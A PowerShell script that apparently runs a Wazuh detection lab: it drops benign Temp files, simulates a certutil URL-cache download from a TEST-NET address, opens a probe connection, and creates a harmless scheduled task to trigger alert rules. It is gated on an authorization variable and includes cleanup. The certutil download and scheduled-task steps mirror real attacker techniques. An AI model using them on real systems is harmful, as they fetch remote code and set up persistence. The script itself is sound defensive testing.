param(
  [switch]$Cleanup
)

$ErrorActionPreference = "Stop"
$tempDrop = Join-Path $env:TEMP "adv_drop.ps1"
$iocPayload = Join-Path $env:TEMP "adv_ioc_payload.ps1"
$probeBin = Join-Path $env:TEMP "adv_probe.bin"
$taskName = "WazuhAdvLabTask"

if ($Cleanup) {
  Remove-Item -Path $tempDrop, $iocPayload, $probeBin -Force -ErrorAction SilentlyContinue
  schtasks.exe /delete /tn $taskName /f 2>$null | Out-Null
  Write-Host "Cleaned up advanced-lab Windows test artifacts."
  exit 0
}

if ($env:WAZUH_ADV_AUTHORIZED -ne "I_OWN_THIS_LAB") {
  throw "Set `$env:WAZUH_ADV_AUTHORIZED = 'I_OWN_THIS_LAB' before running these exercises."
}

Write-Host "[1/4] Dropping benign Temp script and CDB-listed IOC payload (rules 100301, 100302)..."
Set-Content -Path $tempDrop -Value "# Benign advanced-lab Windows Temp drop marker" -Encoding UTF8
# Exact LF payload matching wazuh/lists/ioc-hashes SHA-256:
# f7936021484a35e31dbf29940bbed4aec32c754add1f4cf6ac7e06427e561512
$utf8NoBom = New-Object System.Text.UTF8Encoding($false)
[System.IO.File]::WriteAllText($iocPayload, "# Wazuh advanced lab benign IOC test payload`n", $utf8NoBom)

Write-Host "[2/4] Simulating benign LOLBin URL probe (rule 100331)..."
try {
  $p = Start-Process -FilePath "certutil.exe" -ArgumentList @("-urlcache", "-split", "-f", "http://198.51.100.42/nonexistent.bin", $probeBin) -NoNewWindow -PassThru -ErrorAction SilentlyContinue
  if ($p) {
    $null = $p.WaitForExit(3000)
    if (-not $p.HasExited) { $p.Kill() }
  }
} catch {}

Write-Host "[3/4] Simulating Sysmon NetworkConnect to TEST-NET-2 IOC IP 198.51.100.42 (rule 100332)..."
try {
  $client = New-Object System.Net.Sockets.TcpClient
  $iar = $client.BeginConnect("198.51.100.42", 80, $null, $null)
  $null = $iar.AsyncWaitHandle.WaitOne(2000)
  $client.Close()
} catch {}

Write-Host "[4/4] Creating harmless scheduled task marker (rule 100333)..."
schtasks.exe /create /tn $taskName /tr "cmd.exe /c echo wazuh_adv_lab_ok" /sc ONCE /st 23:59 /f | Out-Null

Write-Host "Done. Check Wazuh Dashboard for rules 100301, 100302, 100331, 100332, 100333."
Write-Host "Run '.\run-windows-exercises.ps1 -Cleanup' when finished."
